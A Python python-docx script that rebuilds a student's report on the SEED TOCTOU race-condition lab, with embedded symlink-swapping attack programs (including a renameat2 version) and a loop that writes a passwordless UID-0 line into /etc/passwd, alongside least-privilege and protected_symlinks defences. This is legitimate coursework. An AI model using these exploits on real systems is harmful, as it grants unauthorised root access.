# -*- coding: utf-8 -*-
import copy
import docx
from docx.shared import Pt
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.oxml.ns import qn
from docx.oxml import OxmlElement

SRC = r"D:\forcollege\wlgfjs\homework\lab11_doc_2023141420127.docx"
OUT = r"D:\forcollege\wlgfjs\homework\lab11_doc_2023141420127_updated.docx"

doc = docx.Document(SRC)
ps = doc.paragraphs
p_title, p_proc, p_env, p_steps, p_imgs, p_xd = ps[17], ps[18], ps[19], ps[20], ps[21], ps[22]
old_xd = ps[23:27]
cover_empties = ps[13:17]  # 封面“评阅意见”之后的空段落(含一个分页符,会导致空白页)
A_BLIP = "{http://schemas.openxmlformats.org/drawingml/2006/main}blip"


def set_decimal_number(paragraph):
    """强制使用十进制编号(numId=2,与“作业题目/实验过程”一致)。"""
    pPr = paragraph._p.get_or_add_pPr()
    numPr = OxmlElement("w:numPr")
    ilvl = OxmlElement("w:ilvl")
    ilvl.set(qn("w:val"), "0")
    numId = OxmlElement("w:numId")
    numId.set(qn("w:val"), "2")
    numPr.append(ilvl)
    numPr.append(numId)
    pStyle = pPr.find(qn("w:pStyle"))
    if pStyle is not None:
        pStyle.addnext(numPr)
    else:
        pPr.insert(0, numPr)


def body_para(anchor, text):
    p = anchor.insert_paragraph_before(style="Normal")
    p.add_run(text)
    return p


def sub_heading(anchor, text):
    p = anchor.insert_paragraph_before(style="Normal")
    r = p.add_run(text)
    r.bold = True
    p.paragraph_format.space_before = Pt(10)
    p.paragraph_format.space_after = Pt(4)
    p.paragraph_format.keep_with_next = True
    return p


def code_block(anchor, text):
    p = anchor.insert_paragraph_before(style="Normal")
    pf = p.paragraph_format
    pf.first_line_indent = Pt(0)
    pf.left_indent = Pt(18)
    pf.line_spacing = 1.0
    pf.space_before = Pt(3)
    pf.space_after = Pt(6)
    pPr = p._p.get_or_add_pPr()
    shd = OxmlElement("w:shd")
    shd.set(qn("w:val"), "clear")
    shd.set(qn("w:color"), "auto")
    shd.set(qn("w:fill"), "F5F5F5")
    pPr.append(shd)
    for i, line in enumerate(text.split("\n")):
        if i:
            p.add_run().add_break()
        r = p.add_run(line)
        r.font.name = "Consolas"
        r.font.size = Pt(9)
        r._element.get_or_add_rPr().rFonts.set(qn("w:eastAsia"), "宋体")
    return p


def image_para(anchor, run_el):
    p = anchor.insert_paragraph_before(style="Normal")
    pf = p.paragraph_format
    pf.alignment = WD_ALIGN_PARAGRAPH.CENTER
    pf.first_line_indent = Pt(0)
    pf.line_spacing = 1.0
    pf.space_before = Pt(6)
    pf.space_after = Pt(3)
    pf.keep_with_next = True
    p._p.append(run_el)
    return p


def caption_para(anchor, text):
    p = anchor.insert_paragraph_before(style="Normal")
    pf = p.paragraph_format
    pf.alignment = WD_ALIGN_PARAGRAPH.CENTER
    pf.first_line_indent = Pt(0)
    pf.line_spacing = 1.0
    pf.space_after = Pt(8)
    r = p.add_run(text)
    r.font.size = Pt(10.5)
    r.font.name = "Times New Roman"
    r._element.get_or_add_rPr().rFonts.set(qn("w:eastAsia"), "宋体")
    return p


def build_blocks(anchor, blocks):
    for kind, content in blocks:
        if kind == "p":
            body_para(anchor, content)
        elif kind == "h2":
            sub_heading(anchor, content)
        elif kind == "code":
            code_block(anchor, content)


title_blocks = [
    ("p", "本实验以 SEED 竞态条件漏洞实验为内容，要求利用一个 setuid root 程序中的 TOCTOU（检查与使用）竞态条件漏洞获取 root 权限，并对两种防护机制进行评估。具体任务如下："),
    ("p", "（1）任务 1 选择目标：以超级用户身份向 /etc/passwd 末尾手动添加记录 test:U6aMy0wojraho:0:0:test:/root:/bin/bash，验证是否无需输入口令即可登录 test 帐户、登录后是否具有 root 权限；验证完成后删除该记录。"),
    ("p", "（2）任务 2.A 模拟慢速机器：在漏洞程序的 access() 与 fopen() 之间插入 sleep(10)，在 10 秒时间窗口内通过符号链接使 /tmp/XYZ 指向 /etc/passwd，演示如何让程序替我们写入具有 root 权限的帐户记录。"),
    ("p", "（3）任务 2.B 真正的攻击：编写攻击程序（先 unlink() 再 symlink()）和自动监控脚本，反复运行漏洞程序直至攻击成功；分析 /tmp/XYZ 所有者变为 root 导致攻击失败的现象，并使用 renameat2(RENAME_EXCHANGE) 的原子交换策略改进攻击程序。"),
    ("p", "（4）防护措施一 最小权限原则：使用 seteuid() 暂时禁用 root 权限修复漏洞程序，再次发动攻击，记录观察结果并给出解释。"),
    ("p", "（5）防护措施二 Ubuntu 内置方案：开启 fs.protected_symlinks=1 后再次攻击，描述观察结果，并回答：此保护方案是如何工作的？它有何限制？"),
    ("p", "（6）提交要求：提交带截图的详细实验报告，说明所做的工作与观察到的现象，对有趣或令人惊讶的观察结果进行解释；列出重要的代码段并附上解释。"),
]

proc_blocks = [
    ("h2", "（一）漏洞原理：access() 与 fopen() 之间的时间窗口"),
    ("p", "存在漏洞的程序 vulp.c 是一个 root 所有的 setuid 程序：普通用户 seed 运行它时，真实用户 ID 仍为 seed，有效用户 ID 则变为 0，程序因此能够写入任何文件。为了避免误覆盖他人文件，程序先用 access() 检查真实用户对 /tmp/XYZ 的写权限，再以 root 身份用 fopen() 打开同一路径追加用户输入，关键代码如下："),
    ("code", "    scanf(\"%50s\", buffer);\n    if (!access(fn, W_OK)) {        /* ① 以真实用户 ID 检查 */\n        fp = fopen(fn, \"a+\");       /* ② 以 root 有效用户 ID 打开 */\n        ..."),
    ("p", "access() 用真实用户 ID 做判断，fopen() 用有效用户 ID 做实际操作，两个调用都以字符串 /tmp/XYZ 解析路径，但解析发生在不同时刻。如果攻击者能在两次调用之间把 /tmp/XYZ 换成指向 /etc/passwd 的符号链接，access() 检查的其实是 /dev/null（seed 可写，检查通过），fopen() 打开的却是 /etc/passwd，而且是以 root 身份打开，于是用户的输入被追加进密码文件。这就是典型的 TOCTOU（Time-of-Check to Time-of-Use）竞态条件。它的危险不只来自时间窗口，更来自窗口内那把本不需要的 root 特权。"),
    ("h2", "（二）任务 1：目标选择与魔法口令"),
    ("p", "/etc/passwd 每行由七个冒号分隔的字段组成，第三个字段是用户 ID。root 之所以是 root，是因为它的 UID 为 0，与用户名无关；因此只要向该文件加入一条 UID 为 0 的记录，就创建了一个 root 权限帐户。密码字段通常写 x，表示哈希存放在 /etc/shadow 中；如果把哈希直接写进第二个字段，系统就不再查询 shadow，可以省去同时修改 shadow 的麻烦。U6aMy0wojraho 是 Ubuntu Live CD 中预留的空口令魔法值（第 6 位是数字 0 而非字母 O），把它放入密码字段后，su test 无需输入口令即可登录。手动添加该记录并验证，既确认了攻击目标可行，也证明后续攻击只要写入同样一行就能取得 root 权限。"),
    ("h2", "（三）任务 2.A：利用放大后的时间窗口"),
    ("p", "为了看清窗口，先在 access() 与 fopen() 之间插入 sleep(10)。运行 vulp 之前让 /tmp/XYZ 指向 /dev/null，access() 以 seed 身份检查会通过；趁程序睡眠的 10 秒用 ln -sf /etc/passwd /tmp/XYZ 把链接改指密码文件；sleep 结束后 fopen() 以 root 身份打开 /etc/passwd 并追加输入，攻击成功。值得注意的是，我们自始至终都没有修改文件名 /tmp/XYZ，改变的只是这个名称在当前时刻所指的对象——符号链接正是让“同名不同物”成立的关键。10 秒窗口把这一过程放大到肉眼可见，但它只是模拟，真实程序中的窗口只有微秒级。"),
    ("h2", "（四）任务 2.B：真实竞态攻击"),
    ("p", "删除 sleep() 后，单次命中概率极低，必须让攻击程序与目标程序并行运行并反复尝试。攻击程序不断 unlink() 旧链接、symlink() 新链接；但链接不能始终指向 /etc/passwd：access() 以真实用户 seed 检查，指向 /etc/passwd 时必然失败并打印 No permission。因此必须让链接在两个目标之间来回切换——指向 /dev/null 时让 access() 通过，指向 /etc/passwd 时让 fopen() 得手，把命中交给概率。基础版攻击程序如下："),
    ("code", "#include <unistd.h>\n\nint main()\n{\n    while (1) {\n        unlink(\"/tmp/XYZ\"); symlink(\"/dev/null\",   \"/tmp/XYZ\");\n        usleep(100);\n        unlink(\"/tmp/XYZ\"); symlink(\"/etc/passwd\", \"/tmp/XYZ\");\n        usleep(100);\n    }\n    return 0;\n}"),
    ("p", "监控脚本循环运行 vulp，每次比较 ls -l /etc/passwd 的输出；一旦密码文件被修改就停止循环并输出 STOP 信息。脚本内容如下："),
    ("code", "#!/bin/bash\nCHECK_FILE=\"ls -l /etc/passwd\"\nold=$($CHECK_FILE)\nnew=$($CHECK_FILE)\nwhile [ \"$old\" == \"$new\" ]\ndo\n    echo \"test:U6aMy0wojraho:0:0:test:/root:/bin/bash\" | ./vulp\n    new=$($CHECK_FILE)\ndone\necho \"STOP... The passwd file has been changed\""),
    ("p", "运行期间终端不断出现 No permission 属正常现象，表示该轮 access() 恰好看到的是 /etc/passwd；出现 STOP... The passwd file has been changed，说明某一次 access() 与 fopen() 之间恰好完成了链接切换，攻击命中。这种攻击没有“必然成功”的路径，只有不断提高尝试次数、等待概率兑现。"),
    ("h2", "（五）攻击程序自身的竞态与原子交换改进"),
    ("p", "第一次攻击成功后可以注意到一个隐患：unlink() 与 symlink() 是两个独立的系统调用，它们之间也存在时间窗口。若 vulp 恰好在此窗口内执行 fopen(fn, \"a+\")，此时文件已被删除，它会以 root 身份新建一个 root 所有的 /tmp/XYZ；而 /tmp 带黏滞位，seed 无权删除他人拥有的文件，攻击程序从此再也无法操作该路径，攻击永久失败。也就是说，攻击者被目标程序的竞态条件“反杀”了：我们在攻击一个有竞态漏洞的程序，自己的攻击程序却存在同样的竞态。"),
    ("p", "解决办法是让替换链接的操作变成原子的。Linux 的 renameat2() 提供 RENAME_EXCHANGE 标志，可以在一次系统调用中交换两个路径，不存在中间状态。改进后的攻击程序只在开始时建立 /tmp/XYZ（→/dev/null）与 /tmp/ABC（→/etc/passwd）两条链接，循环中只做一次原子交换，代码如下："),
    ("code", "#define _GNU_SOURCE\n#include <stdio.h>\n#include <unistd.h>\n\nint main()\n{\n    unsigned int flags = RENAME_EXCHANGE;\n\n    /* 两条符号链接只在开始时建立一次 */\n    unlink(\"/tmp/XYZ\"); symlink(\"/dev/null\",   \"/tmp/XYZ\");\n    unlink(\"/tmp/ABC\"); symlink(\"/etc/passwd\", \"/tmp/ABC\");\n\n    /* 循环内只做原子交换 */\n    while (1) {\n        renameat2(0, \"/tmp/XYZ\", 0, \"/tmp/ABC\", flags);\n        usleep(100);\n    }\n    return 0;\n}"),
    ("p", "交换之后两条链接的指向互换，下一次交换又会换回来，因此无需反复删除和重建。/tmp/XYZ 的指向只会整体地在 /dev/null 与 /etc/passwd 之间切换，目标程序没有任何机会在“链接不存在”的瞬间创建 root 所有的文件，攻击程序自身的竞态条件被彻底消除。"),
    ("h2", "（六）防护一：最小权限原则"),
    ("p", "漏洞的根源不是 access() 检查得不够严，而是程序在不需要 root 的时候仍然带着 root 特权。正确的修复是应用最小权限原则：进入 main() 后立即用 seteuid(getuid()) 把有效用户 ID 降为真实用户 ID，让 access() 与 fopen() 在同一个普通用户身份下工作；同时检查 fopen() 的返回值，避免失败后对空指针写入。修复后的关键代码如下："),
    ("code", "    uid_t euid;\n\n    euid = geteuid();      /* 保存有效 uid(root) */\n    seteuid(getuid());     /* 暂时放弃 root 权限 */\n\n    scanf(\"%50s\", buffer);\n\n    if (!access(fn, W_OK)) {\n        fp = fopen(fn, \"a+\");\n        if (fp == NULL) {                 /* 打不开 = 真实用户确实无权写该文件 */\n            perror(\"fopen\");\n            return 1;\n        }\n        fwrite(\"\\n\", sizeof(char), 1, fp);\n        fwrite(buffer, sizeof(char), strlen(buffer), fp);\n        fclose(fp);\n    }\n    else printf(\"No permission \\n\");"),
    ("p", "修复后，即使攻击者仍然能在检查与使用之间切换链接，fopen() 也只是一个普通用户去打开 /etc/passwd，内核会直接拒绝并返回 NULL，程序打印错误而不写入任何内容。窗口依然存在，但窗口内已没有可利用的特权，攻击失败；而对用户本来就有权写的文件，程序仍能正常工作，功能不受影响。这正说明防护竞态条件的正确思路：与其试图把窗口关死，不如让窗口内没有可被滥用的权力。"),
    ("h2", "（七）防护二：Ubuntu 内置的符号链接保护"),
    ("p", "开启 fs.protected_symlinks=1 后，内核对“全局可写 + 黏滞位”目录（如 /tmp）中的符号链接增加了跟随限制：只有当链接的所有者与跟随进程的文件系统 uid 相同，或链接所有者与目录所有者相同时，才允许跟随。本实验中链接由 seed 创建（所有者 seed），跟随者是有效 uid 为 0 的 vulp，而 /tmp 的所有者是 root；两个条件都不满足，内核在 fopen() 跟随链接时返回 EACCES。至于 access()，内核把它视为“以真实 uid 提出的询问”，此时跟随者（seed）与链接所有者（seed）一致，允许跟随，但随后对 /etc/passwd 的写权限检查仍以真实用户身份进行，结果是不通过，打印 No permission。两种失败叠加，攻击无法成功。"),
    ("p", "这一保护的限制也很明显。第一，它只保护黏滞位且全局可写的目录中的符号链接，普通目录、非黏滞目录中的链接以及硬链接都不在保护范围内。第二，如果攻击者自己拥有目录，链接所有者与目录所有者相同，跟随会被允许，保护完全失效，因此它不能替代最小权限原则。第三，它只阻断“借特权跟随他人创建的链接”这一种场景，并没有消除 access() 与 fopen() 之间的 TOCTOU 窗口本身，其他形式的竞态条件仍可能存在。它是一项纵深防御措施，而不是根治方案。"),
]

env_blocks = [
    ("p", "硬件与虚拟化平台：实验在 Windows 主机上的 VMware Workstation 虚拟机中完成，客户机为 SEED Ubuntu 20.04（x86_64），分配 2 个虚拟 CPU 和 8 GB 内存，网络采用 NAT 模式。"),
    ("p", "软件环境：Ubuntu 20.04 LTS 自带 gcc（9.x）、bash 与 nano；实验以普通用户 seed（口令 dees）登录，需要 root 权限的命令通过 sudo 执行；实验源码与可执行程序统一放在 ~/racecond 目录中。"),
    ("p", "防护机制初始状态：实验开始前执行 sudo sysctl -w fs.protected_symlinks=0 与 sudo sysctl -w fs.protected_regular=0，关闭 Ubuntu 内置的符号链接保护和 /tmp 普通文件保护；任务 6.2 再开启 fs.protected_symlinks=1 进行对照，实验结束后恢复默认值。"),
    ("p", "网络拓扑：本实验是单机本地提权实验，攻击者（seed 进程）与目标特权程序（vulp）运行在同一台虚拟机上，二者通过 /tmp 目录中的文件名 /tmp/XYZ 发生关联，不涉及网络通信，因此没有额外的网络拓扑。"),
]

step_blocks = [
    ("h2", "（一）环境准备：关闭防护机制"),
    ("p", "进入工作目录后，先关闭两项内核防护并确认其取值。由于 fs.protected_* 键的读取同样受 root 权限限制，直接以 seed 身份执行 sysctl 会报 permission denied，需要加 sudo。确认结果两项均为 0 后，再编译漏洞程序。"),
    ("img", 0), ("cap", "图1  关闭 fs.protected_symlinks 与 fs.protected_regular"),
    ("img", 1), ("cap", "图2  确认两项防护机制均已关闭（读取 sysctl 需使用 sudo）"),

    ("h2", "（二）编译 setuid 漏洞程序"),
    ("p", "按照讲义编写 vulp.c（图3），编译后用 chown 把所有者改为 root、chmod 4755 设置 setuid 位。图4 中 ls -l 显示权限为 -rwsr-xr-x、所有者为 root，说明 setuid 位已生效；此后普通用户 seed 运行 vulp 时，其有效用户 ID 变为 0，而真实用户 ID 仍为 seed，漏洞的前提由此成立。"),
    ("img", 2), ("cap", "图3  存在竞态条件漏洞的 vulp.c"),
    ("img", 3), ("cap", "图4  编译并设置 setuid 位后的 vulp"),

    ("h2", "（三）任务 1：验证魔法口令"),
    ("p", "以 root 身份把 test 记录追加到 /etc/passwd 末尾（图5）。执行 su test，在 Password: 处直接按回车即可登录；whoami 显示 root，id 显示 uid=0(root)，证明魔法口令有效且该帐户拥有 root 权限（图6）。验证完成后删除该记录（图7），为任务 2 以普通用户身份实施攻击做准备。"),
    ("img", 4), ("cap", "图5  向 /etc/passwd 末尾追加 test 帐户记录"),
    ("img", 5), ("cap", "图6  免密登录 test，id 显示 uid=0(root)"),
    ("img", 6), ("cap", "图7  删除 test 帐户记录"),

    ("h2", "（四）任务 2.A：模拟慢速机器"),
    ("p", "在 access() 与 fopen() 之间插入 sleep(10)（图8），重新编译并重新设置 setuid 位（图9）。先让 /tmp/XYZ 指向 /dev/null（图10），再以管道方式运行 vulp；在程序暂停的 10 秒内用 ln -sf /etc/passwd /tmp/XYZ 切换链接（图11）。10 秒后 fopen() 以 root 身份打开 /etc/passwd，把 test 行写入其中。图12 验证 tail 输出 test 行且 su test 后 uid=0；最后删除 test 行并清理链接（图13）。"),
    ("img", 7), ("cap", "图8  在 access 与 fopen 之间加入 sleep(10)"),
    ("img", 8), ("cap", "图9  重新编译并恢复 setuid 位"),
    ("img", 9), ("cap", "图10  让 /tmp/XYZ 指向 /dev/null"),
    ("img", 10), ("cap", "图11  在 10 秒窗口内把链接切换到 /etc/passwd 并运行 vulp"),
    ("img", 11), ("cap", "图12  任务 2.A 攻击成功：密码文件中出现 test 行且可获取 root 权限"),
    ("img", 12), ("cap", "图13  任务 2.A 收尾：删除 test 行与 /tmp/XYZ"),

    ("h2", "（五）任务 2.B：基础版竞态攻击"),
    ("p", "删除 sleep(10) 后重新编译，并用 grep 确认源码中已无 sleep（图14）。攻击程序 attack.c（图15）在 /dev/null 与 /etc/passwd 之间反复切换符号链接；监控脚本（图16）循环运行 vulp 并比较 ls -l /etc/passwd 的输出。先运行 ./attack，再运行 ./attack_process.sh：终端先反复出现 No permission，随后输出 STOP... The passwd file has been changed（图17），表示攻击命中；图18 验证 test 帐户再次取得 root 权限。"),
    ("img", 13), ("cap", "图14  删除 sleep 后重新编译，确认源码已无 sleep"),
    ("img", 14), ("cap", "图15  基础版攻击程序 attack.c（在 /dev/null 与 /etc/passwd 之间切换）"),
    ("img", 15), ("cap", "图16  循环运行 vulp 并监控 /etc/passwd 的脚本"),
    ("img", 16), ("cap", "图17  基础版攻击成功，脚本输出 STOP 信息"),
    ("img", 17), ("cap", "图18  验证攻击创建的 test 帐户拥有 root 权限"),

    ("h2", "（六）任务 2.B 改进：renameat2 原子交换"),
    ("p", "清理上一次写入的 test 行以及 /tmp/XYZ、/tmp/ABC（图19）；改进版 attack2.c（图20）只在开始时建立两条链接，循环内用 renameat2(RENAME_EXCHANGE) 原子交换它们的指向，避免 unlink()+symlink() 两步之间被 vulp 抢占而生成 root 所有的 /tmp/XYZ。再次运行监控脚本，很快输出 STOP（图21），图22 验证 test 帐户的 root 权限。"),
    ("img", 18), ("cap", "图19  改进攻击前的清理：删除 test 行与 /tmp/XYZ、/tmp/ABC"),
    ("img", 19), ("cap", "图20  使用 renameat2(RENAME_EXCHANGE) 的原子交换攻击程序"),
    ("img", 20), ("cap", "图21  原子交换攻击成功，脚本输出 STOP 信息"),
    ("img", 21), ("cap", "图22  验证原子交换攻击创建的 test 帐户可获取 root 权限"),

    ("h2", "（七）防护一：最小权限原则修复后再次攻击"),
    ("p", "编写修复版 vulp_fixed.c（图23）：进入 main() 后保存有效 uid 并调用 seteuid(getuid()) 放弃 root 权限，同时对 fopen() 的返回值进行检查。编译并重新设置 setuid 位（图24）。再次攻击前确认两项防护仍为 0、删除 test 行并清理链接（图25）；此处直接读取 sysctl 仍提示 permission denied，说明该键的读取同样需要 sudo。攻击运行期间终端只出现 No permission 与 fopen: Permission denied（图26），脚本始终不输出 STOP，攻击失败。"),
    ("img", 22), ("cap", "图23  最小权限原则修复版 vulp_fixed.c"),
    ("img", 23), ("cap", "图24  编译修复版并设置 setuid 位"),
    ("img", 24), ("cap", "图25  确认防护状态并清理现场（直接读取 sysctl 被拒绝）"),
    ("img", 25), ("cap", "图26  修复版程序遭受攻击：只出现 No permission 与 fopen: Permission denied"),

    ("h2", "（八）防护二：开启 Ubuntu 内置保护后再次攻击"),
    ("p", "先恢复存在漏洞的 vulp 版本（图27），再开启 fs.protected_symlinks=1（图28）。重新运行攻击：终端交替出现 No permission 与 Segmentation fault，脚本永不停止（图29）。原因是 fopen() 以 root 身份跟随 seed 所有的链接时被内核拒绝并返回 NULL，而原程序没有检查返回值，fwrite() 对空指针操作触发段错误。图30 删除 test 行并恢复系统默认防护，实验结束。"),
    ("img", 26), ("cap", "图27  恢复存在漏洞的 vulp 版本"),
    ("img", 27), ("cap", "图28  重新开启 fs.protected_symlinks 保护"),
    ("img", 28), ("cap", "图29  开启保护后攻击失败：No permission 与 Segmentation fault 交替出现"),
    ("img", 29), ("cap", "图30  实验收尾：确认无 test 记录并恢复系统默认防护"),
]

xd_blocks = [
    "这次实验让我第一次亲手把一个“理论上的时间窗口”变成了 root 权限。以前对竞态条件的理解停留在“多线程不加锁会出错”，而 vulp.c 只有单进程、没有并发线程，漏洞却真实存在——问题出在 access() 与 fopen() 两次系统调用之间，文件名 /tmp/XYZ 的含义可以被第三方悄悄改变。这让我认识到 TOCTOU 的本质不只是“数据竞争”，更是“检查与使用之间对象身份的替换”。",
    "攻击实现中最有意思的是链接的切换策略。我原以为让 /tmp/XYZ 一直指向 /etc/passwd 就够了，实际运行时终端却不断刷 No permission：access() 用真实用户 seed 做检查，链接指向 /etc/passwd 时永远没有写权限。必须在 /dev/null 与 /etc/passwd 之间来回切换，让检查落在 /dev/null 上、让打开落在 /etc/passwd 上。看到 STOP... 出现的那一刻，我对“概率攻击”和“时间窗口”有了具体的感受——成功不是必然，而是大量重复之后概率的兑现。",
    "更让我意外的是攻击程序自己也有竞态条件：unlink() 与 symlink() 不是原子的，目标程序可能在两步之间以 root 创建 /tmp/XYZ，而 /tmp 的黏滞位让 seed 再也删不掉它，攻击从此永久失败。改用 renameat2(RENAME_EXCHANGE) 原子交换两条链接之后问题消失。这个“攻击者的竞态被目标程序反杀”的插曲让我印象很深：无论是写安全代码还是写攻击代码，非原子操作都是共同的天敌。",
    "两种防护的对比也很有启发。seteuid 修复并没有“加强检查”，而是让程序干脆不带特权运行——检查和使用都以普通用户身份执行，窗口仍然存在，但窗口内已无特权可用，这是最小权限原则的威力。Ubuntu 的 protected_symlinks 则是在内核层拒绝 root 跟随 /tmp 中由他人创建的符号链接，开启后攻击确实失败；但它的保护范围仅限黏滞位且全局可写的目录，如果攻击者拥有目录，链接所有者与目录所有者相同，保护就会失效。它降低了风险，却不能替代正确的权限设计。",
    "实验中的一些小问题也让我积累了经验：读取 fs.protected_* 这类 sysctl 键同样需要 sudo，直接读取会报 permission denied；每次重新编译 vulp 后都必须重新 chown root 和 chmod 4755，否则 setuid 位丢失，攻击怎么都不会成功；动手前备份 /etc/passwd、给虚拟机拍快照，才能在实验出错时从容恢复。整体上，这次实验把课堂上的 TOCTOU、最小权限和符号链接保护串成了一条完整的攻防链条，收获很大。",
]

# 0) 去掉封面后的空段落与多余分页符,让“作业题目”从第 2 页顶部开始
for p in cover_empties:
    p._p.getparent().remove(p._p)
p_title.paragraph_format.page_break_before = True

# 1) 作业题目（插在“实验过程”之前）
build_blocks(p_proc, title_blocks)
# 2) 实验过程（插在“实验环境与网络拓扑”之前）
build_blocks(p_env, proc_blocks)
# 3) 实验环境（插在“实验步骤”之前）
build_blocks(p_steps, env_blocks)

# 统一章节编号:3 实验环境与网络拓扑、4 实验步骤
set_decimal_number(p_env)
p_steps.style = doc.styles["Heading 1"]
set_decimal_number(p_steps)

# 4) 实验步骤：把原来同一段里的截图拆成“步骤文字 + 图片 + 图注”
img_runs = [r._r for r in p_imgs.runs if r._r.findall(".//" + A_BLIP)]
print("image runs in paragraph:", len(img_runs))
assert len(img_runs) == 31, "expected 31 screenshots"
img_runs = img_runs[1:]  # 丢弃误插入的第一张无关截图
assert len(img_runs) == 30
img_copies = [copy.deepcopy(r) for r in img_runs]
p_imgs._p.getparent().remove(p_imgs._p)

for kind, content in step_blocks:
    if kind == "img":
        image_para(p_xd, img_copies[content])
    elif kind == "cap":
        caption_para(p_xd, content)
    else:
        build_blocks(p_xd, [(kind, content)])

# 5) 心得体会：删除旧内容，写入新内容
for p in old_xd:
    p._p.getparent().remove(p._p)
for text in xd_blocks:
    p = doc.add_paragraph(style="Normal")
    p.add_run(text)

doc.save(OUT)
print("saved:", OUT)
